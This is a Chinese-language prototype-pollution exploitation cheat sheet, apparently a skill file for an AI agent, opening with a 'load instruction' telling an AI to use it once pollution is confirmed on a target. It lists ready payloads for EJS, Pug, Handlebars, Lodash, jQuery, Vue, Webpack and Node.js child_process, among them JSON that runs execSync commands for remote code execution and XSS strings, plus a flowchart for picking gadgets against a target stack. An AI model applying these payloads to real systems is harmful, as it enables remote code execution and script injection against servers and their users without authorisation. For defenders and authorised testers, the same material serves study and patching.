# 原型污染 —— 已知 Gadget 参考

> **AI LOAD INSTRUCTION**：用于原型污染利用的全面 gadget 对照表。当你已确认 PP 并需要为目标框架/库查找匹配的 gadget 时加载本文件。每个条目包含被污染的属性、触发条件、影响（XSS/RCE）以及受影响的版本。

---

## 1. EXPRESS 模板引擎（服务端 → RCE）

### EJS（Embedded JavaScript）

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `outputFunctionName` | `"x;process.mainModule.require('child_process').execSync('id');s"` | 任何 `res.render()` 调用 | RCE | 所有会合并 `opts` 的版本 |
| `destructuredLocals` | Array injection to control variable declarations | `res.render()` | RCE | EJS 3.x |
| `escapeFunction` | 将转义函数替换为代码 | 带 HTML 转义的 `res.render()` | RCE | EJS 2.x–3.x |
| `client` | `true` → 改变编译模式 | `res.render()` | 代码路径变化 | 全部 |

```json
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('COMMAND');s"}}
```

### Pug（原名 Jade）

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `block` | `{"type":"Text","val":"x]);process.mainModule.require('child_process').execSync('COMMAND');//"}` | `pug.compile()` / `pug.render()` | RCE | Pug 2.x–3.x |
| `self` | `true` + `line` 注入 | 模板编译 | RCE | Pug 2.x |
| `debug` | `true` → 输出源代码 | 模板编译 | 信息泄露 | 全部 |
| `compileDebug` | `true` → 包含调试信息 | 模板编译 | 信息泄露 | 全部 |

```json
{"__proto__":{"block":{"type":"Text","val":"x]);process.mainModule.require('child_process').execSync('COMMAND');//"}}}
```

### Jade（旧版）

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `self` | `true` | `jade.render()` | 代码路径变化 → RCE 链 | Jade 1.x |
| `debug` | `true` | 编译 | 源码泄露 | 全部 |

### Mustache / Handlebars

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `type` | `"Program"` 携带恶意 body | `Handlebars.compile()` | RCE | Handlebars 4.x |
| `allowProtoMethodsByDefault` | `true` | 任意模板渲染 | 启用原型方法访问 | Handlebars 4.6+ |
| `allowProtoPropertiesByDefault` | `true` | 任意模板渲染 | 启用原型属性访问 | Handlebars 4.6+ |
| `helpers` | 自定义 helper 函数 | 含 `{{helper}}` 的模板 | RCE | 全部 |

```json
{"__proto__":{"allowProtoMethodsByDefault":true,"allowProtoPropertiesByDefault":true}}
```

### Nunjucks

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `type` | `"Code"` 且 value 包含恶意代码 | `nunjucks.render()` | RCE | Nunjucks 3.x |
| `autoesc` | `false` → 禁用自动转义 | 模板渲染 | XSS 升级 | 全部 |

### Twig.js

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `allowInlineIncludes` | `true` | 模板包含 | 文件包含 | Twig.js 1.x |
| `rethrow` | 自定义函数 | 错误处理 | 代码执行 | Twig.js 1.x |

---

## 2. LODASH

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `sourceURL` | `"\u000ajavascript:alert(1)//"` | `_.template()` 执行 | XSS | Lodash < 4.17.21 |
| `template` | 模板字符串 | `_.template()` | 代码注入 | 全部 |
| `imports._.templateSettings.interpolate` | 自定义正则 | `_.template()` | 代码注入 | 全部 |

存在漏洞的函数（合并 sink，并非 gadget）：
- `_.merge(target, source)` —— 深度合并，会写入原型
- `_.defaultsDeep(target, source)` —— 同上
- `_.set(obj, path, value)` —— 当 path 为 `__proto__.x` 时
- `_.setWith(obj, path, value)` —— 同上

```javascript
// Pollution via merge:
_.merge({}, JSON.parse('{"__proto__":{"sourceURL":"\\u000ajavascript:alert(1)//"}}'));
// Trigger:
_.template('hello')();
```

---

## 3. JQUERY

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `innerHTML` | `"<img src=x onerror=alert(1)>"` | DOM 操作 | XSS | jQuery 2.x–3.x |
| `src` | `"javascript:alert(1)"` | 元素创建 | XSS | 全部 |
| `href` | `"javascript:alert(1)"` | 链接创建 | XSS | 全部 |
| `text` | 恶意字符串 | 对空元素调用 `.text()` | 内容注入 | 全部 |

存在漏洞的函数（合并 sink）：
- `$.extend(true, {}, userInput)` —— 首参数为 `true` 的深度合并
- `$.fn.extend()` —— 当以攻击者输入调用时

---

## 4. ANGULAR.JS（1.x）

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `__defineGetter__` | 重写 toString/valueOf | `$interpolate` / `$compile` | XSS | Angular 1.x |
| `$parent` | 作用域链操纵 | 模板表达式 | 沙箱绕过 | Angular 1.x < 1.6 |
| `charset` | 修改后的 charset | HTTP 拦截器 | 响应操纵 | Angular 1.x |

Angular 沙箱逃逸 + PP：如果 PP 禁用了沙箱检查，`{{constructor.constructor('alert(1)')()}}` 可能生效。

---

## 5. VUE.JS

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `template` | `"<div v-html='\"<img src=x onerror=alert(1)>\"'></div>"` | 未显式指定模板的组件创建 | XSS | Vue 2.x |
| `render` | 自定义 render 函数 | 组件挂载 | 代码执行 | Vue 2.x |
| `staticRenderFns` | render 函数数组 | 组件渲染 | 代码执行 | Vue 2.x |
| `compilerOptions` | 修改后的编译选项 | 模板编译 | 多种影响 | Vue 3.x |

---

## 6. WEBPACK

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `output.library` | 修改后的库名称 | 构建过程 | 输出代码注入 | Webpack 4.x–5.x |
| `output.auxiliaryComment` | 通过注释注入代码 | 构建过程 | 构建产物中的 XSS | Webpack 4.x |
| `devtool` | `"eval"` → 启用 eval 模式 | 构建过程 | 代码执行路径 | Webpack 4.x–5.x |

Webpack 的 PP 在**构建时**而非运行时可利用。在 CI/CD 攻击链中很有用。

---

## 7. FASTIFY

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `reply.view` 选项 | 模板引擎选项（与 EJS/Pug gadget 相同） | `reply.view()` | RCE | Fastify + point-of-view |
| `rewriteUrl` | URL 重写函数 | 请求路由 | 访问控制绕过 | Fastify 3.x |
| `schema` | 修改后的校验 schema | 路由校验 | 校验绕过 | Fastify 3.x–4.x |

---

## 8. NODE.JS 核心

| 被污染属性 | Payload | 触发条件 | 影响 | 版本 |
|---|---|---|---|---|
| `shell` | `"node"` 或 `"/bin/sh"` | 未显式指定 shell 的 `child_process.spawn()` | RCE | 所有 Node.js 版本 |
| `NODE_OPTIONS` | `"--require /path/to/evil.js"` | `child_process.fork()` / `.spawn()` | RCE | Node.js 8+ |
| `argv0` | 恶意参数 | `child_process.spawn()` | 代码注入 | 全部 |
| `env` | 自定义环境变量 | 未显式指定 env 的 `child_process.spawn()` | ENV 注入 | 全部 |
| `input` | stdin 数据 | `child_process.execSync()` | 数据注入 | 全部 |
| `stdio` | 修改后的 stdio 配置 | `child_process.spawn()` | 文件描述符操纵 | 全部 |

```json
{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/cmdline"}}
```

---

## 9. 其他库

### minimist（参数解析器）

```bash
# CLI argument pollution:
node app.js --__proto__.polluted yes
# Pollutes Object.prototype.polluted = "yes"
```

受影响：minimist < 1.2.6

### yargs

与 minimist 类似 —— CLI 参数解析可能污染原型。

### qs（查询字符串解析器）

```
# URL query pollution:
?__proto__[polluted]=yes
?__proto__.polluted=yes
```

qs 版本 < 6.0.4 允许通过嵌套方括号进行原型污染。

### destr（JSON 解析器）

```javascript
destr('{"__proto__":{"polluted":"yes"}}')
// Older versions allow PP through JSON parsing
```

### json5

```javascript
JSON5.parse('{"__proto__":{"polluted":"yes"}}')
// Older versions may pollute prototype
```

---

## 10. GADGET 选择流程图

```
Identified target stack?
│
├── Server-side Node.js
│   ├── Express + template engine?
│   │   ├── EJS → outputFunctionName (highest success rate)
│   │   ├── Pug → block.type + block.val
│   │   ├── Handlebars → allowProtoMethodsByDefault + template chain
│   │   ├── Nunjucks → type: Code
│   │   └── Unknown → try EJS gadget first (most common)
│   │
│   ├── Fastify + point-of-view?
│   │   └── Same template gadgets apply via reply.view
│   │
│   ├── child_process used? (likely yes in any Node.js app)
│   │   └── shell + NODE_OPTIONS → universal Node.js RCE
│   │
│   └── No template / no child_process?
│       └── Try status/header pollution for impact demonstration
│
├── Client-side JavaScript
│   ├── jQuery?
│   │   └── $.extend(true,...) sink + innerHTML/src gadget
│   │
│   ├── Lodash?
│   │   └── _.merge/defaultsDeep sink + _.template sourceURL gadget
│   │
│   ├── Angular 1.x?
│   │   └── $interpolate + sandbox bypass
│   │
│   ├── Vue 2.x?
│   │   └── template property pollution
│   │
│   └── None of the above?
│       └── Generic DOM property pollution (src, href, innerHTML)
│
└── Build pipeline (CI/CD)
    └── Webpack output.library / devtool pollution
```
